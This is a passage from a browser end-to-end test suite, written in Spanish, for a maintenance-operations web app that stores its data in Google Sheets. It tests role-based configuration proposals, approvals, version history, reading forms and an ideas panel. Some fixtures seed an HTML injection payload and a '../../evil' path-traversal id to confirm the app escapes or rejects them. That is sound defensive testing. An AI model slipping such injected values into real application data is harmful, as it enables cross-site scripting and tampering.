    check('Perú: una lectura de decorado guarda, su Total Runs pasa al Plan, y un admin la elimina (queda marcada en la hoja)',
      /^Lectura LDE-0001(-\w+)? de CD1 guardada\. Horas de CD1 actualizadas\./.test(r.decoradoMsg) && dec.CcdTotalRuns === '5300' && dec.CcdNivelAceite === 'Medio'
      && horasDe('CD1') === '5300' && r.eliminada && dec.Estado === 'Eliminada',
      { msg: r.decoradoMsg, fila: dec, horas: horasDe('CD1'), eliminada: r.eliminada });
    check('Perú: Máquinas de Formación sin lista de máquinas (se escriben la máquina y la sección) y guarda',
      r.formacion.tipo === 'INPUT' && r.formacion.seccion === 'INPUT' && /IS 3 guardado/.test(r.formacion.msg)
      && filaDe('ReporteMaquinasFormacion', 'Maquina', 'IS 3').Seccion === '4', r.formacion);
    check('Perú: el Dashboard de Reportes muestra el cumplimiento de su reporte de compresores y de cada pestaña de lecturas, por día',
      r.dashboard.bloque && r.dashboard.tarjetas === 'compresores' && r.dashboard.formatos === 'larr,lsec,ldry,lrec,ldec,leme,lvac'
      && /Cumplimiento: 14% \(2 de 14 reportes · 2 equipos × 7 días\)/.test(r.dashboard.secadores), r.dashboard);
    check('Perú: Variables tiene un apartado por pestaña de lecturas, con los equipos por formato, y grafica las variables numéricas del formato del equipo (también en el catálogo del bot)',
      r.variables.pestanas === 'compresores,larr,lsec,ldry,lrec,ldec,leme,lvac'
      && r.variables.menu === 'Compresores,Arrancadores,Secadores,Drycoolers,Recirculación,Decorado,Emergencia,Bombas de Vacío'
      && r.variables.grupos === 'Secador Fusheng:4 | Secador Ingersoll Rand / Emergencia:4 | Secador Kaeser:4 | Secador Risheng:2'
      && r.variables.graficas === 10 && r.variables.amperimetro === '42.5' && !/Estado|historial|Información/.test(r.variables.titulos)
      && r.variables.catalogo === 'FusAmperimetro,FusVoltimetro,FusPresionDescargaRefrigerante,FusPresionSuccionRefrigerante,FusPresionEntradaAire,FusPresionSalidaAire,FusTempEntradaAire,FusTempSalidaAire,FusTempEntradaAgua,FusTempSalidaAgua',
      r.variables);
    check('Perú (reportes técnicos): sin errores de JS', !errs.length, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Configuración de la operación: un editor propone una pestaña de
    // lecturas, un admin la aprueba, arma un formato y lo publica; sale en
    // Reportes, Variables y el Dashboard sin tocar el código. Las variables
    // se archivan (no se borran), hay historial y se vuelve a una versión.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.soacha.spreadsheetId);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.confirmarAccion = async () => true; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      window.pedirDatos = async () => ({ nota: 'Ya existe otra igual' });
      googleAccessToken = 'SESS.x'; operacionAutenticada = true;
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const como = (rol, nombre) => { usuarioRol = rol; currentUser = { name: nombre, email: nombre }; _aplicarRolUI(); };
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const menu = () => [...document.querySelectorAll('#sidebarOperaciones [data-onclick^="showPanel"]')].map(x => x.textContent.trim().replace(/\s+/g, ' '));
      const out = {};
      // Operario: no ve Configuración ni puede abrirla.
      como('operario', 'Oscar Operario'); renderSidebarOperaciones();
      out.menuOperario = menu().some(t => t.startsWith('Configuración'));
      await showPanel('configuracion'); out.abreOperario = document.getElementById('panel-configuracion').classList.contains('active');
      // Editor: propone una pestaña nueva (pide el motivo).
      como('editor', 'Eva Editora'); renderSidebarOperaciones();
      out.rolEditor = document.getElementById('userRol')?.textContent;
      out.menuEditor = menu().some(t => t.startsWith('Configuración'));
      await showPanel('configuracion'); await espera(200);
      out.vacio = document.getElementById('cfgFormatos').textContent.includes('todavía no tiene pestañas');
      cfgNuevaPestana();
      valor('cfgPesLabel', 'Torres'); valor('cfgPesTitulo', 'Lectura de Torre de Enfriamiento');
      await cfgGuardarEdicion(); out.sinMotivo = document.getElementById('cfgEditorMsg').textContent;
      document.getElementById('cfgMotivo').value = 'Llegaron las torres nuevas';
      await cfgGuardarEdicion(); await espera(50);
      out.avisoEditor = avisos.pop();
      cfgMostrarSubTab('aprobar'); await espera(50);
      out.misPropuestas = document.getElementById('cfgAprobar').textContent.replace(/\s+/g, ' ');
      out.publicadaTrasProponer = _cfgActivos('soacha', 'pestana').length;
      // Admin: la ve por aprobar (también en el menú) y la aprueba.
      como('admin', 'Ana Admin'); renderSidebarOperaciones();
      out.menuAdmin = menu().find(t => t.startsWith('Configuración'));
      await showPanel('configuracion'); await espera(200);
      cfgMostrarSubTab('aprobar'); await espera(50);
      out.porAprobar = document.getElementById('cfgAprobar').textContent.replace(/\s+/g, ' ');
      out.contador = document.getElementById('cfgContadorAprobar').textContent;
      const prop = _cfgPendientes('soacha')[0];
      await cfgAprobarPropuesta(prop.Codigo); await espera(50);
      const pestana = _cfgActivos('soacha', 'pestana')[0];
      out.pestana = pestana && { ...pestana.Datos, version: pestana.Version, por: pestana.Por };
      out.propuestaAprobada = _cfgDe('soacha').propuestas[0].EstadoPropuesta;
      // Admin: arma el formato de la torre y lo publica.
      cfgMostrarSubTab('formatos'); await espera(50);
      const clave = _cfgClavePestana(pestana);
      cfgNuevoFormato(clave);
      valor('cfgForTitulo', 'Torre Evapco');
      const equipos = _cfgEquiposDeSede('soacha').flatMap(g => g.equipos).slice(0, 2);
      out.equipos = equipos;
      equipos.forEach(eq => { const cb = document.querySelector(`#cfgEquipos input[value="${CSS.escape(eq)}"]`); cb.checked = true; cb.dispatchEvent(new Event('change')); });
      cfgAgregarCampo(); valor('cfgC2_label', 'Temperatura de agua'); valor('cfgC2_unidad', '°C');
      const req = document.querySelector('[data-campo="2"] .cfg-check input'); req.checked = true; req.dispatchEvent(new Event('change'));
      cfgAgregarCampo(); valor('cfgC3_tipo', 'lista'); valor('cfgC3_label', 'Ventilador'); valor('cfgC3_opciones', 'Apagado, Encendido');
      document.querySelector('[data-campo="3"] .cfg-check:nth-of-type(2) input').click();
      out.vistaPrevia = [...document.querySelectorAll('#cfgVistaPrevia label')].map(l => l.textContent.trim()).join(' | ');
      cfgQuitarCampo(1); // "Observaciones": no se publicó, se quita del todo
      out.campos = [...document.querySelectorAll('#cfgFormatos .cfg-campo input[id$="_label"]')].map(i => i.value).join(',');
      await cfgGuardarEdicion(); await espera(50);
      out.avisoPublicado = avisos.pop();
      const formato = _cfgActivos('soacha', 'formato')[0];
      out.formato = formato && { titulo: formato.Datos.titulo, version: formato.Version, cols: formato.Datos.campos.map(c => c.col), equipos: formato.Datos.equipos };
      out.listaFormatos = document.getElementById('cfgFormatos').textContent.replace(/\s+/g, ' ');
      // Reportes: la pestaña sale, con el formulario del formato.
      await showPanel('cronograma'); await espera(300);
      const tab = document.getElementById('cronTab-' + clave);
      out.tabVisible = !!tab && getComputedStyle(tab).display !== 'none' && getComputedStyle(document.getElementById('cronGrupoTecnicos')).display !== 'none';
      cronMostrarSubTab(clave); await espera(300);
      valor(clave + '_tecnico', 'Otras'); document.getElementById(clave + '_tecnicoOtro').value = 'Luis Técnico';
      valor(clave + '_equipo', equipos[0]); await espera(30);
      const [cEstado, cTemp, cVent] = formato.Datos.campos.map(c => c.col);
      out.formulario = [...document.querySelectorAll(`#${clave}_campos label`)].map(l => l.textContent.trim()).join(' | ');
      valor(`${clave}_${cEstado}`, 'Operando');
      await guardarLecturaFormato(clave); out.faltaTemp = document.getElementById(clave + '_msg').textContent;
      document.getElementById(`${clave}_${cTemp}`).value = '28.5'; valor(`${clave}_${cVent}`, 'Encendido');
      await guardarLecturaFormato(clave); await espera(100);
      out.guardada = document.getElementById(clave + '_msg').textContent;
      out.hoja = pestana.Datos.hoja;
      // Variables y Dashboard.
      const ap = _apartadosVariablesDe('soacha').find(a => a.key === clave);
      out.variables = ap ? { label: ap.label, lista: ap.lista(), campos: ap.fuentes[0].campos(equipos[0]).map(c => c.label) } : null;
      out.cumplimiento = !!document.querySelector(`[data-cumplimiento-formato="${clave}"]`);
      // Cambiar el formato: archivar la temperatura y agregar la presión.
      await showPanel('configuracion'); await espera(100);
      cfgEditarFormato(formato.Id);
      out.botonArchivar = document.querySelector('[data-campo="1"] .cfg-campo-botones button:last-child').textContent;
      cfgQuitarCampo(1);
      cfgAgregarCampo(); const n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Presión de agua'); valor(`cfgC${n}_unidad`, 'psi');
      out.archivadas = document.querySelector('.cfg-archivados summary')?.textContent;
      await cfgGuardarEdicion(); await espera(50);
      const v2 = _cfgItem('soacha', formato.Id);
      out.v2 = { version: v2.Version, archivada: v2.Datos.campos.find(c => c.col === cTemp).archivado, nueva: v2.Datos.campos.map(c => c.col).filter(c => !formato.Datos.campos.some(x => x.col === c)) };
      await showPanel('cronograma'); await espera(200);
      cronMostrarSubTab(clave); await espera(300);
      valor(clave + '_equipo', equipos[0]); await espera(30);
      out.formulario2 = [...document.querySelectorAll(`#${clave}_campos label`)].map(l => l.textContent.trim()).join(' | ');
      out.lecturaVieja = _htmlDocumentoLecturaFormato(_pestanaFormato(clave), _lecturasFormato[clave][0], false).includes('28.5');
      valor(clave + '_tecnico', 'Otras'); document.getElementById(clave + '_tecnicoOtro').value = 'Luis Técnico';
      valor(`${clave}_${cEstado}`, 'En espera'); document.getElementById(`${clave}_${out.v2.nueva[0]}`).value = '41';
      await guardarLecturaFormato(clave); await espera(100);
      out.guardada2 = document.getElementById(clave + '_msg').textContent;
      // Historial: v1 y v2 del formato y v1 de la pestaña; volver a la v1.
      await showPanel('configuracion'); await espera(50);
      cfgMostrarSubTab('historial'); await espera(200);
      out.historial = [...document.querySelectorAll('#cfgHistorial tbody tr')].map(tr => [...tr.cells].slice(1, 6).map(td => td.textContent.trim().replace(/\s+/g, ' ')).join(' / '));
      await cfgVolverAVersion(formato.Id, 1); await espera(200);
      const v3 = _cfgItem('soacha', formato.Id);
      out.v3 = { version: v3.Version, temp: !v3.Datos.campos.find(c => c.col === cTemp).archivado, presion: v3.Datos.campos.find(c => c.col === out.v2.nueva[0]) };
      // Un editor con un cambio pendiente no puede hacer otro encima; el admin lo rechaza con motivo.
      como('editor', 'Eva Editora');
      await showPanel('configuracion'); await espera(50);
      cfgEditarFormato(formato.Id); valor('cfgForTitulo', 'Torre Evapco 2');
      document.getElementById('cfgMotivo').value = 'Cambio de nombre';
      await cfgGuardarEdicion(); await espera(50);
      cfgEditarFormato(formato.Id); out.bloqueado = avisos.pop(); out.editorAbierto = !!_cfgEdicion;
      como('admin', 'Ana Admin');
      const prop2 = _cfgPendientes('soacha')[0];
      out.cambios2 = _cfgCambios('formato', _cfgItem('soacha', formato.Id).Datos, prop2.Datos, prop2.Accion);
      await cfgRechazarPropuesta(prop2.Codigo); await espera(50);
      out.rechazo = _cfgDe('soacha').propuestas.find(x => x.Codigo === prop2.Codigo);
      out.rechazo = { estado: out.rechazo.EstadoPropuesta, nota: out.rechazo.Nota, por: out.rechazo.RevisadoPor };
      // Una fila dañada o con código no se aplica ni se pinta como HTML.
      return { out, clave, cols: { cEstado, cTemp, cVent }, avisos };
    });
    const { out, clave } = r;
    check('Configuración: el operario no la ve ni la abre; el editor sí (rol "Editor"), y una pestaña nueva pide el motivo y queda como propuesta, sin publicarse',
      !out.menuOperario && !out.abreOperario && out.rolEditor === 'Editor' && out.menuEditor && out.vacio
      && /por qué el cambio/.test(out.sinMotivo) && /propuesta PR-0001/.test(out.avisoEditor) && /PR-0001/.test(out.misPropuestas) && /Pendiente/.test(out.misPropuestas)
      && out.publicadaTrasProponer === 0, out);
    check('Configuración: el admin la ve por aprobar (con el número en el menú), con lo que cambia, y al aprobarla queda publicada y anotada',
      /Configuración\s*1$/.test(out.menuAdmin) && out.contador === '1' && /Pestaña nueva "Torres" \(Lectura de Torre de Enfriamiento\)/.test(out.porAprobar)
      && /Llegaron las torres nuevas/.test(out.porAprobar) && out.pestana && out.pestana.label === 'Torres' && out.pestana.hoja === 'LecturasTorres'
      && /^[A-Z]{3}$/.test(out.pestana.codigo) && out.pestana.version === 1 && out.pestana.por === 'Eva Editora' && out.propuestaAprobada === 'Aprobada',
      { menu: out.menuAdmin, contador: out.contador, porAprobar: out.porAprobar.slice(0, 300), pestana: out.pestana, aprob: out.propuestaAprobada });
    check('Configuración: el admin arma un formato (equipos, número con unidad obligatorio, lista graficable) con vista previa y lo publica',
      out.equipos.length === 2 && /Temperatura de agua \[°C\] \*/.test(out.vistaPrevia) && /Ventilador/.test(out.vistaPrevia) && out.campos === 'Estado del equipo,Temperatura de agua,Ventilador'
      && /Publicado \(versión 1\)/.test(out.avisoPublicado) && out.formato && out.formato.titulo === 'Torre Evapco' && out.formato.version === 1
      && out.formato.cols.length === 3 && out.formato.cols.every(c => /^C[a-z0-9]{4}[A-Z]/.test(c)) && /TemperaturaDeAgua$/.test(out.formato.cols[1])
      && /Torre Evapco/.test(out.listaFormatos) && /Creado en la app · v1/.test(out.listaFormatos),
      { vistaPrevia: out.vistaPrevia, campos: out.campos, aviso: out.avisoPublicado, formato: out.formato });
    check('Configuración: el formato sale en Reportes (pide lo obligatorio y guarda en su hoja), en Variables (lo numérico y la lista graficable) y en el Dashboard',
      out.tabVisible && out.formulario === 'Estado del equipo * | Temperatura de agua [°C] * | Ventilador' && /Temperatura de agua/.test(out.faltaTemp)
      && /guardada/.test(out.guardada) && out.variables && out.variables.label === 'Torres' && out.variables.lista.join() === out.equipos.join()
      && out.variables.campos.join(' | ') === 'Temperatura de agua [°C] | Ventilador' && out.cumplimiento,
      { tab: out.tabVisible, form: out.formulario, falta: out.faltaTemp, guardada: out.guardada, variables: out.variables, cump: out.cumplimiento });
    const hojaLect = fake.hoja(id, out.hoja), enc = hojaLect[0] || [];
    const col = c => enc.indexOf(c);
    const pub = fake.hoja(id, 'CfgPublicada'), hist = fake.hoja(id, 'CfgHistorial'), props = fake.hoja(id, 'CfgPropuestas');
    check('Configuración: todo queda en la hoja de la sede: lo vigente (una fila por elemento), cada versión, las propuestas y las lecturas con una columna por variable (la nueva también)',
      pub.length === 3 && hist.length === 5 && props.length === 3 && /guardada/.test(out.guardada2)
      && [r.cols.cEstado, r.cols.cTemp, r.cols.cVent, out.v2.nueva[0]].every(c => col(c) > 0) && hojaLect.length === 3
      && hojaLect[1][col(r.cols.cTemp)] === '28.5' && hojaLect[1][col(r.cols.cVent)] === 'Encendido' && hojaLect[2][col(out.v2.nueva[0])] === '41' && hojaLect[2][col('Formato')] === 'Torre Evapco',
      { pub: pub.length, hist: hist.length, props: props.length, enc, filas: hojaLect.slice(1), guardada2: out.guardada2 });
    check('Configuración: una variable publicada se archiva (no se borra): sale del formulario, la lectura vieja la conserva; la nueva toma su propia columna',
      out.botonArchivar === 'Archivar' && /Variables archivadas \(1\)/.test(out.archivadas) && out.v2.version === 2 && out.v2.archivada === true
      && out.v2.nueva.length === 1 && /PresionDeAgua$/.test(out.v2.nueva[0]) && out.formulario2 === 'Estado del equipo * | Ventilador | Presión de agua [psi]' && out.lecturaVieja,
      { boton: out.botonArchivar, archivadas: out.archivadas, v2: out.v2, form: out.formulario2, vieja: out.lecturaVieja });
    check('Configuración: el historial muestra cada versión (quién la hizo, quién la publicó y por qué) y "Volver a esta versión" publica una nueva igual a la anterior, sin perder las variables que se agregaron después (quedan archivadas)',
      out.historial.length === 3 && /Torre Evapco \/ v2 vigente \/ Cambiar \/ Ana Admin \/ Ana Admin/.test(out.historial[0])
      && out.historial.some(h => /Torres \/ v1 vigente \/ Crear"Llegaron las torres nuevas" \/ Eva Editora \/ Ana Admin/.test(h))
      && out.v3.version === 3 && out.v3.temp && out.v3.presion && out.v3.presion.archivado === true, { historial: out.historial, v3: out.v3 });
    check('Configuración: con una propuesta pendiente no se hace otro cambio encima; el admin ve qué cambia y la rechaza con motivo',
      /propuesta PR-0002(-\w+)? por aprobar/.test(out.bloqueado) && !out.editorAbierto && out.cambios2.join(' ') === 'Nombre: "Torre Evapco" → "Torre Evapco 2".'
      && out.rechazo.estado === 'Rechazada' && out.rechazo.nota === 'Ya existe otra igual' && out.rechazo.por === 'Ana Admin',
      { bloqueado: out.bloqueado, abierto: out.editorAbierto, cambios: out.cambios2, rechazo: out.rechazo });
    check('Configuración: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Configuración en Perú: un formato del sistema se cambia desde la app
    // (mismas columnas) y "Volver al original" lo deja como era. Un operario
    // solo lee la configuración (no escribe nada en ella), y una fila dañada
    // o con código en la hoja no se aplica ni se pinta como HTML.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.peru.spreadsheetId);
    const malo = JSON.stringify({ label: '<img src=x id=inyectada>', titulo: 'x', hoja: 'LecturasMalas', codigo: 'LMA' });
    fake.crear(id, 'CfgPublicada', [['Id', 'Tipo', 'Nombre', 'Version', 'Datos', 'Estado', 'Por', 'Fecha'],
      ['cfg-malo0001', 'pestana', 'x', '1', malo, 'Activo', 'x', ''],
      ['cfg-roto0001', 'formato', 'Roto', '1', '{no es json', 'Activo', 'x', ''],
      ['../../evil', 'pestana', 'x', '1', JSON.stringify({ label: 'Mala', titulo: 'x', hoja: 'LecturasMala', codigo: 'LMB' }), 'Activo', 'x', ''],
      ['cfg-tipo0001', 'script', 'x', '1', '{}', 'Activo', 'x', '']]);
    const operario = await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; operacionAutenticada = true;
      operacionActual = 'peru'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.peru.spreadsheetId;
      usuarioRol = 'operario'; currentUser = { name: 'Oscar Operario', email: 'o' }; _aplicarRolUI();
      // Operario: lee la configuración (y los equipos y técnicos agregados) y no escribe nada en ella.
      await cargarConfiguracion({ forzar: true }); await cargarEquiposAgregados(); await cargarTecnicosOperacion();
      return { aplicadas: _cfgDe('peru').publicada.map(x => x.Id) };
    });
    const escriturasOperario = fake.peticiones.filter(x => x.metodo !== 'GET');
    const leidas = fake.peticiones.filter(x => x.metodo === 'GET').map(x => decodeURIComponent(x.ruta)).join(' ');
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.confirmarAccion = async () => true; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      const como = (rol, nombre) => { usuarioRol = rol; currentUser = { name: nombre, email: nombre }; _aplicarRolUI(); };
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const out = {};
      // Admin: la pestaña con código en el nombre sale como texto.
      como('admin', 'Ana Admin');
      await showPanel('configuracion'); await espera(200);
      out.lista = document.getElementById('cfgFormatos').textContent.replace(/\s+/g, ' ');
      out.inyectada = !!document.getElementById('inyectada');
      // Cambia el formato del sistema de las bombas (Recirculación).
      cfgEditarFormatoSistema('lrec', 'bombasDrycoolers');
      out.prefijo = _cfgEdicion.datos.prefijo;
      out.campos = _cfgEdicion.datos.campos.map(c => c.col + ':' + c.tipo + (c.unidad ? '[' + c.unidad + ']' : '')).join(',');
      valor('cfgC6_label', 'Presión bomba 5 (respaldo)');
      cfgAgregarCampo(); const n = _cfgEdicion.datos.campos.length - 1;
      valor(`cfgC${n}_label`, 'Caudal'); valor(`cfgC${n}_unidad`, 'm3/h');
      await cfgGuardarEdicion(); await espera(50);
      const item = _cfgDe('peru').publicada.find(x => x.Datos.base === 'bombasDrycoolers');
      out.item = item && { version: item.Version, cols: item.Datos.campos.map(c => c.col) };
      out.chip = document.getElementById('cfgFormatos').textContent.includes('Cambiado en la app · v1');
      await showPanel('cronograma'); await espera(200);
      cronMostrarSubTab('lrec'); await espera(300);
      valor('lrec_equipo', 'Sistema de Recirculación'); await espera(30);
      out.formulario = [...document.querySelectorAll('#lrec_campos label')].map(l => l.textContent.trim()).join(' | ');
      out.variables = _apartadosVariablesDe('peru').find(a => a.key === 'lrec').fuentes[0].campos('Sistema de Recirculación').map(c => c.col).join(',');
      // Volver al original.
      await showPanel('configuracion'); await espera(100);
      await cfgArchivar(item.Id); await espera(50);
      await showPanel('cronograma'); await espera(200);
      cronMostrarSubTab('lrec'); await espera(300);
      valor('lrec_equipo', 'Sistema de Recirculación'); await espera(30);
      out.original = [...document.querySelectorAll('#lrec_campos label')].map(l => l.textContent.trim()).join(' | ');
      return out;
    });
    check('Configuración: una fila dañada, de otro tipo o con un id raro no se aplica; un texto con código se pinta como texto',
      operario.aplicadas.join() === 'cfg-malo0001' && r.lista.includes('<img src=x id=inyectada>') && !r.inyectada, { aplicadas: operario.aplicadas, inyectada: r.inyectada });
    check('Configuración: un formato del sistema se cambia desde la app con sus mismas columnas (la variable nueva toma una propia) y sale en Reportes y Variables',
      /Bombas de los drycoolers/.test(r.lista) && /Del sistema/.test(r.lista) && r.prefijo === 'Bdr' && /^BdrPresionSalida:numero,BdrPresionEntrada:numero,BdrBomba1:numero\[psi\]/.test(r.campos)
      && r.item && r.item.version === 1 && r.item.cols.slice(0, 7).join() === 'BdrPresionSalida,BdrPresionEntrada,BdrBomba1,BdrBomba2,BdrBomba3,BdrBomba4,BdrBomba5'
      && r.item.cols[7] === 'BdrCaudal' && r.chip && /Presión bomba 5 \(respaldo\) \[psi\] \| Caudal \[m3\/h\]$/.test(r.formulario) && /BdrBomba5,BdrCaudal$/.test(r.variables),
      { campos: r.campos, item: r.item, chip: r.chip, form: r.formulario, vars: r.variables });
    check('Configuración: "Volver al original" deja el formato del sistema como era',
      /Presión bomba 5 \[psi\]$/.test(r.original) && !/Caudal/.test(r.original), r.original);
    check('Configuración: un operario lee la configuración (y los equipos y técnicos agregados) sin escribir nada en ella ni pedir las propuestas',
      escriturasOperario.length === 0 && /CfgPublicada/.test(leidas) && /EquiposAgregados/.test(leidas) && /TecnicosOperacion/.test(leidas) && !/CfgPropuestas/.test(leidas),
      { escrituras: escriturasOperario.map(x => x.metodo + ' ' + decodeURIComponent(x.ruta)), leidas });
    check('Configuración (Perú): sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Ideas y mejoras: cualquiera propone (con captura), todos las ven con
    // su estado; un admin responde. Quien no es admin solo AGREGA filas.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    const operario = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      window.alert = () => {}; const avisos = []; window.aviso = m => avisos.push(m);
      window._postScriptFotos = async c => ({ json: async () => ({ ok: true, driveFileId: 'FOTOIDEA0001xyz', tipo: c.tipo }) });
      window._prepararFotoParaSubir = async (f, n) => ({ nombreArchivo: n + '.jpg', mimeType: 'image/jpeg', base64: 'AAAA' });
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'operario'; currentUser = { name: 'Oscar Operario', email: 'o' }; _aplicarRolUI();
      operacionActual = 'zipaquira2'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      renderSidebarOperaciones();
      const out = { menu: [...document.querySelectorAll('#sidebarOperaciones [data-onclick^="showPanel"]')].map(x => x.textContent.trim()).filter(t => /Ideas|Configuración/.test(t)) };
      await showPanel('mejoras'); await espera(200);
      out.vacio = document.getElementById('mejorasContenido').textContent.includes('Todavía no hay ideas');
      document.getElementById('mejTitulo').value = 'x'; await enviarMejora(); out.corta = document.getElementById('mejMsg').textContent;
      document.getElementById('mejTitulo').value = 'Avisar cuando un compresor pase de 90 °C';
      await enviarMejora(); out.sinSeccion = document.getElementById('mejMsg').textContent;
      document.getElementById('mejSeccion').value = 'Variables';
      document.getElementById('mejDescripcion').value = 'Que llegue un correo <b>al jefe</b>';
      const dt = new DataTransfer(); dt.items.add(new File(['x'], 'captura.png', { type: 'image/png' }));
      const inp = document.getElementById('mejFoto'); inp.files = dt.files; inp.dispatchEvent(new Event('change'));
      await enviarMejora(); await espera(50);
      out.aviso = avisos.pop();
      out.lista = document.getElementById('mejorasContenido').textContent.replace(/\s+/g, ' ');
      out.negrita = !!document.querySelector('#mejorasContenido .mej-texto b');
      out.foto = !!document.querySelector('#mejorasContenido a[data-visor-foto="FOTOIDEA0001xyz"]');
      out.adminControles = !!document.querySelector('.mej-admin');
      return out;
    });
    const escrituras = fake.peticiones.filter(x => x.metodo !== 'GET').map(x => x.metodo + ' ' + decodeURIComponent(x.ruta).replace(/\?.*/, ''));
    const admin = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a' }; _aplicarRolUI();
      await cargarMejoras(); renderSidebarOperaciones();
      const out = { menu: [...document.querySelectorAll('#sidebarOperaciones [data-onclick^="showPanel"]')].map(x => x.textContent.trim().replace(/\s+/g, ' ')).find(t => /^Ideas/.test(t)) };
      await showPanel('mejoras'); await espera(100);
      const cod = _mejorasDe('zipaquira2')[0].Codigo;
      document.getElementById('mejEstado_' + cod).value = 'Aprobada';
      document.getElementById('mejResp_' + cod).value = 'Lo armamos con las alertas de Configuración';
      await responderMejora(cod); await espera(50);
      out.lista = document.getElementById('mejorasContenido').textContent.replace(/\s+/g, ' ');
      renderSidebarOperaciones();
      out.menuDespues = [...document.querySelectorAll('#sidebarOperaciones [data-onclick^="showPanel"]')].map(x => x.textContent.trim().replace(/\s+/g, ' ')).find(t => /^Ideas/.test(t));
      return out;
    });
    const hoja = fake.hoja(id, 'Mejoras');
    check('Ideas y mejoras: cualquiera propone una (pide qué y dónde), con captura; el texto se pinta como texto y la lista dice su estado',
      operario.menu.join() === 'Ideas y mejoras' && operario.vacio && /Cuenta en una frase/.test(operario.corta) && /Elige en qué parte/.test(operario.sinSeccion)
      && /tu idea quedó como IDEA-0001/.test(operario.aviso) && /Avisar cuando un compresor pase de 90 °C/.test(operario.lista) && /Nueva/.test(operario.lista)
      && /<b>al jefe<\/b>/.test(operario.lista) && !operario.negrita && operario.foto && !operario.adminControles, operario);
    check('Ideas y mejoras: quien no es admin solo agrega filas (crea la pestaña con sus encabezados como primera fila)',
      escrituras.length === 3 && /^POST :batchUpdate/.test(escrituras[0]) && escrituras.slice(1).every(x => /^POST \/values\/Mejoras!A:\w+:append$/.test(x))
      && hoja[0].join() === 'Codigo,Fecha,Por,Rol,Seccion,Titulo,Descripcion,FotoId,Estado,Respuesta,RespondidoPor,FechaRespuesta' && hoja[1][2] === 'Oscar Operario' && hoja[1][3] === 'Operario'
      && hoja[1][7] === 'FOTOIDEA0001xyz', { escrituras, hoja });
    check('Ideas y mejoras: el admin ve cuántas hay nuevas en el menú y responde (estado y respuesta)',
      admin.menu === 'Ideas y mejoras 1' && /Aprobada/.test(admin.lista) && /Respuesta de Ana Admin: Lo armamos con las alertas/.test(admin.lista)
      && admin.menuDespues === 'Ideas y mejoras' && hoja[1][8] === 'Aprobada' && hoja[1][10] === 'Ana Admin', { admin, fila: hoja[1] });
    check('Ideas y mejoras: sin errores de JS', !errs.length, errs.slice(0, 3));
    await ctx.close();
  }
  {
    // Configuración → Listas y Plantillas de orden: se agregan tipos de orden
    // (los del sistema no se tocan; lo agregado se archiva) y una plantilla
    // llena Nueva orden. Son de la sede: en otra sede no salen.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      document.getElementById('loginOverlay')?.remove();
      let preguntas = 0; window.confirmarAccion = async () => { preguntas++; return true; }; window.alert = () => {};
      const avisos = []; window.aviso = m => avisos.push(m);
      googleAccessToken = 'SESS.x'; operacionAutenticada = true; usuarioRol = 'admin'; currentUser = { name: 'Ana Admin', email: 'a', initials: 'AA' }; _aplicarRolUI();
      operacionActual = 'soacha'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.soacha.spreadsheetId;
      const valor = (id, v) => { const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('change')); };
      const opciones = id => [...document.getElementById(id).options].map(o => o.value).filter(Boolean).join(',');
      const out = {};
      await showPanel('configuracion'); await espera(100);
      cfgMostrarSubTab('listas'); await espera(50);
      out.listas = [...document.querySelectorAll('#cfgListas .card-head .cfg-cabeza-titulo')].map(x => x.textContent.trim());
      cfgEditarLista('tiposOrden');
      document.getElementById('cfgListaNuevo').value = 'preventivo'; cfgListaAgregar(); out.repetido = document.getElementById('cfgListaMsg').textContent;
      document.getElementById('cfgListaNuevo').value = 'Lubricación'; cfgListaAgregar();
      document.getElementById('cfgListaNuevo').value = 'Inspección'; cfgListaAgregar();
      await cfgGuardarEdicion(); await espera(50);
      out.fTipo = opciones('f_tipo'); out.eTipo = opciones('e_tipo'); out.filtro = opciones('filtroTipo'); out.dash = _dashTipos().join(',');
      // Archivar "Inspección": ya no sale para crear, pero sí al editar y en los filtros.
      cfgEditarLista('tiposOrden'); out.botonQuitar = document.querySelector('.cfg-valores li button').textContent;
      cfgListaQuitar('Inspección');
      await cfgGuardarEdicion(); await espera(50);
      out.fTipo2 = opciones('f_tipo'); out.eTipo2 = opciones('e_tipo');
      out.cambios = _cfgCambios('lista', { valores: ['Lubricación', 'Inspección'], archivados: [] }, _cfgValoresLista('soacha', 'tiposOrden') && { valores: ['Lubricación'], archivados: ['Inspección'] }, 'editar');
